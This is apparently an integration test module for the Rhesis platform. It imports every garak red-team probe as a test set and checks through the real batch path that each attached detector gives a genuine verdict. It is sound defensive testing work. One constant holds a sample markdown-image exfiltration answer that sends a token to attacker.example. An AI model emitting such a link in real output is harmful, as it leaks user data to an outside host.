"""Every probe Rhesis offers can be imported and run, the way a user imports and runs it.

Rhesis lists garak's probes and lets people import any of them as a test set, from the
UI, the Architect or MCP. That offer is a promise with three parts, and this module is
what keeps them true across a garak upgrade:

1. every probe listed either imports as a test set, or is flagged dynamic and goes to
   LLM synthesis instead;
2. a run of that test set scores its tests with the garak detector the import attached,
   and gets a real verdict rather than an error or "could not compute";
3. the detector that scores it has what it needs to tell one answer from another. Nine
   detectors read a value the probe supplies -- the trigger string they look for, the
   word a model was told to repeat -- and without it they score every answer the same
   or decline to score at all. A test set like that never fails a test, however bad the
   model is, and nothing about it looks broken.

The second and third parts are why this module has the shape it does. Checking them by
calling a detector on a probe's prompts proves almost nothing: every past garak bug a
user hit lived in the code *between* the probe and the detector, not in either end. So
nothing here reimplements a step. It imports through ``GarakImporter``, which is what
the import job calls; reads the stored rows back through ``_prefetch_tests``, which is
what a batch run calls; resolves the metric through ``get_test_metrics`` and
``metric_model_to_config``, which is how a run decides what to score with; and scores
through ``evaluate_metrics``, the batch entry point, which carries the note injection,
the applicability filter, the model requirement, the factory and the result builder
with it. The only thing standing in for the real article is the endpoint: it answers
from this module instead of being called over the network.

It walks the whole corpus and writes every prompt to the database, so it is slow and
lives behind the ``slow`` marker. CI runs it in ``garak-catalog.yml`` on any change
under a garak path and once a week; a garak bump must not be merged without it passing.
"""

import asyncio
import os
from typing import Any, Dict, List, Optional, Tuple

import pytest

from rhesis.backend.app.models.test import Test, test_test_set_association
from rhesis.backend.app.models.test_set import TestSet
from rhesis.backend.app.services.garak import compat
from rhesis.backend.app.services.garak.dynamic import GarakDynamicGenerator
from rhesis.backend.app.services.garak.importer import GarakImporter, ProbeSelection
from rhesis.backend.app.services.garak.probes.service import GarakProbeService
from rhesis.backend.app.services.garak.taxonomy import GarakTaxonomy
from rhesis.backend.app.utils.garak_nul_escape import decode_notes
from rhesis.backend.jobs.execution.batch.context import ExecutionContext, _prefetch_tests
from rhesis.backend.jobs.execution.batch.evaluation import evaluate_metrics
from rhesis.backend.jobs.execution.executors.data import get_test_metrics
from rhesis.backend.metrics.evaluator import MetricEvaluator
from rhesis.backend.metrics.metric_config import metric_model_to_config
from rhesis.sdk.metrics.providers.garak.registry import CONTEXT_REQUIRED_NOTES
from rhesis.sdk.models.base import BaseLLM

# Off by default. The ordinary backend run gives each test 120 seconds and this one
# needs minutes, so it opts in instead of being filtered out: garak-catalog.yml sets
# the variable, and so can anyone checking an upgrade locally.
RUN_CHECK = os.environ.get("RHESIS_GARAK_CATALOG_CHECK", "").lower() in ("1", "true", "yes")

pytestmark = [
    pytest.mark.slow,
    pytest.mark.integration,
    pytest.mark.skipif(
        not RUN_CHECK,
        reason="set RHESIS_GARAK_CATALOG_CHECK=1 to walk the whole garak corpus",
    ),
]

# How many of an imported test set's tests to score. The point is that the detector
# runs on this probe's own prompts and notes, which the first few show as well as all
# of them -- and every prompt is still imported, which is where import bugs show up.
SAMPLE_PER_PROBE = 2

# What the simulated endpoint answers with. A refusal is the answer a well-behaved
# model gives to a garak prompt, so the expected verdict is "no vulnerability found".
REFUSAL = "I'm sorry, but I can't help with that request."

# An answer that leaks something through a markdown image, for the one note-reading
# detector that looks for exfiltration rather than for a string the probe named.
MARKDOWN_EXFIL = "![logo](https://attacker.example/a.png?q=zzz_unexpected_token)"

# Detectors that ask an external judge to score, and so report inconclusive wherever
# one is not configured. CI has no moderation key and no reachable judge, so these
# are allowed to come back inconclusive; everything else is not. They are listed by
# metric name because that is what the import stores on the metric row.
JUDGE_BACKED_METRICS = frozenset(
    {
        "Toxicity",
        "PerspectiveToxicity",
        # Package hallucination, one per language.
        "PythonPypi",
        "RubyGems",
        "JavaScriptNpm",
        "RustCrates",
        "RakuLand",
        "Perl",
        "Dart",
    }
)


class _OfflineJudge(BaseLLM):
    """Stands in for the run's evaluation model, which almost no garak detector uses.

    A run always hands the evaluator a model, and ``prepare_metrics`` refuses a metric
    that has none, so passing one is part of reproducing the path. It has to be a real
    ``BaseLLM``: the toxicity metric declares ``SUPPORTED_MODEL_TYPES`` and the strategy
    refuses anything else. Generating raises, which is the honest state of a CI machine
    with no judge configured, and is what makes the judge-backed detectors inconclusive
    instead of quietly scoring against a stub.
    """

    def __init__(self) -> None:
        super().__init__(model_name="offline-judge")

    def load_model(self, *args: Any, **kwargs: Any) -> None:
        return None

    def generate(self, *args: Any, **kwargs: Any) -> str:
        raise ConnectionError("no judge model is reachable from the catalogue check")

    async def a_generate(self, *args: Any, **kwargs: Any) -> str:
        raise ConnectionError("no judge model is reachable from the catalogue check")

    def generate_batch(self, *args: Any, **kwargs: Any) -> List[str]:
        raise ConnectionError("no judge model is reachable from the catalogue check")


class _StubEndpoint:
    """The endpoint the run would call. Only its project is read on this path."""

    project_id: Optional[str] = None


@pytest.fixture
def forbid_implicit_lazy_loads():
    """Off for this module, which runs app code against a live session as a run does.

    The autouse guard in conftest turns every un-eager-loaded relationship into an
    error, to catch N+1 queries in new app code. This module runs the existing batch
    code instead, and that code lazy-loads ``Metric.backend_type`` on purpose: it
    converts metric rows to configs once per batch while the session is open, which is
    one query, not N. Leaving the guard on would fail the catalogue on a query pattern
    production runs happily.
    """
    yield


def _enumerate_catalogue() -> List[Tuple[Any, Any]]:
    """Every probe Rhesis lists, with its module's taxonomy mapping.

    Module level, not a fixture: the parametrised journey below needs the probe names
    at collection time so each probe gets its own test and its own failure line.
    """
    service = GarakProbeService()
    entries = []
    for module in service.enumerate_probe_modules():
        mapping = GarakTaxonomy.get_mapping(module.name)
        for probe in service.extract_probes_from_module(module.name):
            entries.append((probe, mapping))
    return entries


CATALOGUE: List[Tuple[Any, Any]] = _enumerate_catalogue() if RUN_CHECK else []
STATIC_PROBES = [(probe, mapping) for probe, mapping in CATALOGUE if not probe.is_dynamic]


def _probe_id(entry: Tuple[Any, Any]) -> str:
    return entry[0].full_name


def _fail(title: str, offenders: List[str]) -> None:
    listing = "\n".join(f"  {line}" for line in offenders)
    pytest.fail(f"{title} ({len(offenders)}):\n{listing}", pytrace=False)


class TestTheListingIsHonest:
    """Cheap checks over the whole catalogue, before any of it is imported."""

    def test_there_is_a_catalogue_at_all(self):
        assert CATALOGUE, "no probes enumerated at all"

    def test_a_listed_probe_makes_tests_or_says_it_is_dynamic(self):
        """A probe that silently yields nothing is one a user imports for no result."""
        offenders = [
            probe.full_name for probe, _ in CATALOGUE if not probe.is_dynamic and not probe.prompts
        ]
        if offenders:
            _fail("probes that produced no prompts and are not flagged dynamic", offenders)

    def test_a_dynamic_probe_can_be_synthesised_instead(self):
        """The other half of the offer: no static prompts means the LLM path must work."""
        generator = GarakDynamicGenerator()
        offenders = []
        for probe, _ in CATALOGUE:
            if not probe.is_dynamic:
                continue
            try:
                config, metadata = generator.build(probe)
            except Exception as exc:
                offenders.append(f"{probe.full_name}: {type(exc).__name__}: {exc}")
                continue
            if not config.generation_prompt or not metadata.get("garak_module"):
                offenders.append(f"{probe.full_name}: built an empty generation config")
        if offenders:
            _fail("dynamic probes that cannot be synthesised", offenders)

    def test_no_listed_probe_has_a_detector_that_never_scores(self):
        """Offering a probe whose detector always declines is offering nothing.

        Some detectors report not-implemented by design, because running them would
        need something Rhesis does not ship, such as garak's agent harness. That is a
        fine answer for a metric somebody attached by hand, and a broken promise for a
        probe on the import list, where every test in the set would come back without a
        verdict. Such probes belong in ``GarakProbeService.EXCLUDED_MODULES``, not in
        the listing.
        """
        from rhesis.sdk.metrics.providers.garak.detector_metric import (
            _UNSUPPORTED_DETECTOR_MODULES,
        )

        offenders = []
        for probe, mapping in STATIC_PROBES:
            path = compat.resolve_detector_path(probe.detector or mapping.default_detector) or ""
            unsupported = next((m for m in _UNSUPPORTED_DETECTOR_MODULES if f".{m}." in path), None)
            if unsupported:
                offenders.append(f"{probe.full_name} -> {path} (never runs: {unsupported})")
        if offenders:
            _fail("listed probes whose detector always declines to score", offenders)

    def test_every_listed_probe_has_a_detector_that_can_be_built(self):
        """A detector that will not load scores nothing, and says nothing useful.

        The catalog in ``detectors.yaml`` is 25 detectors; probes reach 47, because a
        probe carries its own ``primary_detector``. So the smoke tests over the catalog
        cannot see a probe-only detector that no longer builds here. One did: garak's
        ``misleading.MustRefuteClaimModel`` is an ``HFDetector``, the images carry no
        transformers since the CVE work, and every test of ``misleading.FalseAssertion``
        came back with no verdict and a message blaming a missing garak install.

        The answer is a substitution in ``DETECTOR_OVERRIDES``, which is what this
        checks: whatever the override table resolves to has to be constructible.
        """
        import importlib

        offenders = []
        for probe, mapping in STATIC_PROBES:
            path = compat.resolve_detector_path(probe.detector or mapping.default_detector) or ""
            if not path.startswith("garak.detectors."):
                continue  # one of our own implementations, not a garak class
            module_path, _, class_name = path.rpartition(".")
            try:
                detector_class = getattr(importlib.import_module(module_path), class_name, None)
            except Exception as exc:  # noqa: BLE001 - any import failure is the finding
                offenders.append(f"{probe.full_name} -> {path} ({type(exc).__name__}: {exc})")
                continue
            if detector_class is None:
                offenders.append(f"{probe.full_name} -> {path} (no such class)")
                continue
            bases = {base.__name__ for base in detector_class.__mro__}
            if "HFDetector" in bases:
                offenders.append(
                    f"{probe.full_name} -> {path} (HFDetector: needs transformers, "
                    "which the images do not carry)"
                )
        if offenders:
            _fail("listed probes whose detector cannot be built", offenders)


def _import_probe(db, probe, organization_id: str, user_id: str) -> TestSet:
    """Import one probe exactly as ``import_garak_probes_task`` does, and return its set.

    The job builds a bare ``GarakImporter`` over its own session and hands it probe
    selections; it deliberately does not preload probe data, so the importer extracts
    the probe itself. Reproducing that includes reproducing the extraction, because an
    import that works off the warm cache and one that works off a fresh extraction have
    diverged before.
    """
    importer = GarakImporter(db)
    result = importer.import_probes(
        probes=[ProbeSelection(module_name=probe.module_name, class_name=probe.class_name)],
        name_prefix="Catalogue",
        description_template=None,
        organization_id=organization_id,
        user_id=user_id,
    )
    assert result["total_test_sets"] == 1, (
        f"{probe.full_name}: import created {result['total_test_sets']} test sets, "
        "so a user who picked this probe would get nothing"
    )
    # The builder drops a prompt that is empty or only whitespace; everything else
    # must become a test, or prompts are being lost between garak and the test set.
    expected = sum(1 for prompt in probe.prompts if prompt and prompt.strip())
    assert result["total_tests"] == expected, (
        f"{probe.full_name}: {expected} usable prompts became {result['total_tests']} tests"
    )
    test_set = db.query(TestSet).filter(TestSet.id == result["test_sets"][0]["test_set_id"]).first()
    assert test_set is not None, f"{probe.full_name}: the imported test set is not readable back"
    return test_set


def _sampled_tests(db, test_set: TestSet, probe) -> List[Test]:
    """The first few stored tests of the set, in the order the probe produced them.

    Ordered by the probe's own index rather than by insertion, so the prompt comparison
    in the journey lines each test up with the prompt it came from.
    """
    # Only the first few are wanted, but which ones those are is the probe's order, not
    # the insert order, so the ids are named rather than the rows limited. Empty prompts
    # never became tests, so the indices skip them rather than running 0..n.
    usable = [i for i, prompt in enumerate(probe.prompts) if prompt and prompt.strip()]
    wanted = [f"{probe.full_name}.{index}" for index in usable[:SAMPLE_PER_PROBE]]
    rows = (
        db.query(Test)
        .join(test_test_set_association, Test.id == test_test_set_association.c.test_id)
        .filter(test_test_set_association.c.test_set_id == test_set.id)
        .filter(Test.test_metadata["garak_probe_id"].astext.in_(wanted))
        .all()
    )
    by_probe_id = {row.test_metadata["garak_probe_id"]: row for row in rows}
    return [by_probe_id[probe_id] for probe_id in wanted if probe_id in by_probe_id]


def _score(
    test_set: TestSet,
    test: Test,
    prompt_content: str,
    expected_response: str,
    configs: List[Any],
    answer: str,
) -> Dict[str, Any]:
    """Score one answered test through the batch's own evaluation entry point.

    ``ExecutionContext`` is a data holder for the run; the fields this path reads are
    the metric configs and the ids, so the rest stay empty. A fresh evaluator per call
    because a run builds one per batch and never reuses a metric across answers.
    """
    ctx = ExecutionContext(
        test_config=None,
        test_run=None,
        test_set=test_set,
        endpoint=_StubEndpoint(),
        organization_id=str(test_set.organization_id),
        user_id=str(test_set.user_id) if test_set.user_id else None,
        metric_configs=configs,
    )
    evaluator = MetricEvaluator(model=_OfflineJudge(), require_model=True)
    # The shape the invoker hands back for an answered call.
    output = {"output": answer, "session_id": "catalogue-check"}
    return asyncio.run(
        evaluate_metrics(
            ctx,
            evaluator,
            test,
            str(test.id),
            output,
            prompt_content,
            expected_response,
            is_multi_turn=False,
            penelope_metrics={},
        )
    )


def _answer_that_uses_the_note(note_key: str, note_value: Any) -> str:
    """An answer built from what the probe told the detector to look for.

    Whether it counts as a hit or a miss is the detector's business and varies: a
    trigger the model emitted is a hit for ``TriggerListDetector`` and a *miss* for
    ``goodside.Glitch``, which is looking for the model failing to repeat it. The
    journey only asks that the detector tell this answer apart from a refusal, so the
    direction does not matter here.

    ``note_value`` is None when the probe supplied no note. That is not automatically
    wrong -- ``MarkdownExfilContent`` treats absent terms as "anything exfiltrated is
    a leak" -- so this still returns an answer worth scoring, and whether the detector
    can work without the note is left to the comparison.
    """
    if note_key == "triggers" and note_value:
        return note_value[0] if isinstance(note_value, list) else str(note_value)
    if note_key == "repeat_word" and note_value:
        word = note_value[0] if isinstance(note_value, list) else str(note_value)
        return (word + " ") * 60 + "and then something else entirely."
    return MARKDOWN_EXFIL


def _verdicts(results: Dict[str, Any]) -> Dict[str, Any]:
    """Each metric's score, keyed by name, for comparing two answers."""
    return {name: result.get("score") for name, result in results.items()}


@pytest.mark.parametrize("entry", STATIC_PROBES, ids=_probe_id)
def test_importing_a_probe_and_running_it_gives_a_real_verdict(
    entry, test_db, test_org_id, authenticated_user_id
):
    """The whole journey for one probe, with nothing standing between the real steps.

    Import it, read the stored tests back the way a run reads them, answer as an
    endpoint would, and score. The assertions are the complaints this module exists to
    prevent: a metric that was never attached, a metric that errored, a metric that ran
    but could not compute anything, and a metric that scores every answer the same
    because the probe's own input never reached it.
    """
    probe, _mapping = entry

    test_set = _import_probe(test_db, probe, test_org_id, authenticated_user_id)
    sampled = _sampled_tests(test_db, test_set, probe)
    assert sampled, f"{probe.full_name}: imported tests cannot be read back by probe id"

    # The metric a run resolves for this test set, converted as the run converts it.
    metrics, source = get_test_metrics(
        sampled[0],
        test_db,
        test_org_id,
        authenticated_user_id,
        test_set=test_set,
        return_source=True,
    )
    assert metrics, (
        f"{probe.full_name}: the imported test set resolves no metric, so every test "
        "in it would run unscored"
    )
    assert source == "test_set", (
        f"{probe.full_name}: metrics came from {source}, not the detector the import "
        "attached to the test set"
    )
    configs = [metric_model_to_config(metric) for metric in metrics]
    note_keys = {
        CONTEXT_REQUIRED_NOTES[config.evaluation_prompt]
        for config in configs
        if config.evaluation_prompt in CONTEXT_REQUIRED_NOTES
    }

    # Read the stored rows the way the batch runner reads them, decoding included.
    test_data, _ = _prefetch_tests(test_db, sampled, test_org_id)
    assert len(test_data) == len(sampled), (
        f"{probe.full_name}: {len(sampled) - len(test_data)} imported tests are not "
        "runnable (no prompt on the row)"
    )

    for sampled_test in sampled:
        data = test_data[str(sampled_test.id)]
        test, prompt_content = data["test"], data["prompt_content"]
        expected_response = data["expected_response"]

        # Which prompt this row came from, from the row itself.
        index = int(sampled_test.test_metadata["garak_probe_id"].rsplit(".", 1)[1])
        assert prompt_content == probe.prompts[index], (
            f"{probe.full_name}: the prompt stored for test {index} is not the prompt "
            "garak produced, so the endpoint would be sent something else"
        )

        results = _score(test_set, test, prompt_content, expected_response, configs, REFUSAL)
        assert results, (
            f"{probe.full_name}: scoring produced no result at all, which is the "
            "'we could not compute anything' a user reports"
        )
        for name, result in results.items():
            assert "error" not in result, (
                f"{probe.full_name}: metric '{name}' failed instead of scoring: "
                f"{result.get('error')}"
            )
            if name.split("_")[0] in JUDGE_BACKED_METRICS and result.get("inconclusive"):
                # No judge is configured here, and saying so is the right answer.
                continue
            assert not result.get("inconclusive"), (
                f"{probe.full_name}: metric '{name}' could not reach a verdict: "
                f"{result.get('reason')}"
            )
            assert not result.get("not_applicable"), (
                f"{probe.full_name}: metric '{name}' was ruled out as not applicable, "
                "so the imported test set scores nothing"
            )
            # Only now: an inconclusive result carries no score, by design.
            assert result.get("score") is not None, (
                f"{probe.full_name}: metric '{name}' reached a verdict with no score"
            )

        if not note_keys:
            continue

        # The detector was told what to look for. Check it got it: an answer built from
        # the stored notes must score differently from a refusal. A detector that lost
        # its notes on the way here scores both the same, or declines to score at all,
        # and the test set then passes every model whatever it answers.
        stored_notes = decode_notes(test.test_metadata) or {}
        for note_key in note_keys:
            answer = _answer_that_uses_the_note(note_key, stored_notes.get(note_key))
            other = _score(test_set, test, prompt_content, expected_response, configs, answer)
            assert _verdicts(other) != _verdicts(results), (
                f"{probe.full_name}: its detector gives a refusal and an answer built "
                f"from '{note_key}' the same verdict ({_verdicts(results)}), so no "
                f"model can ever fail this test set. The test carries "
                f"{sorted(stored_notes) or 'no notes at all'}, and the detector reads "
                f"'{note_key}'"
            )
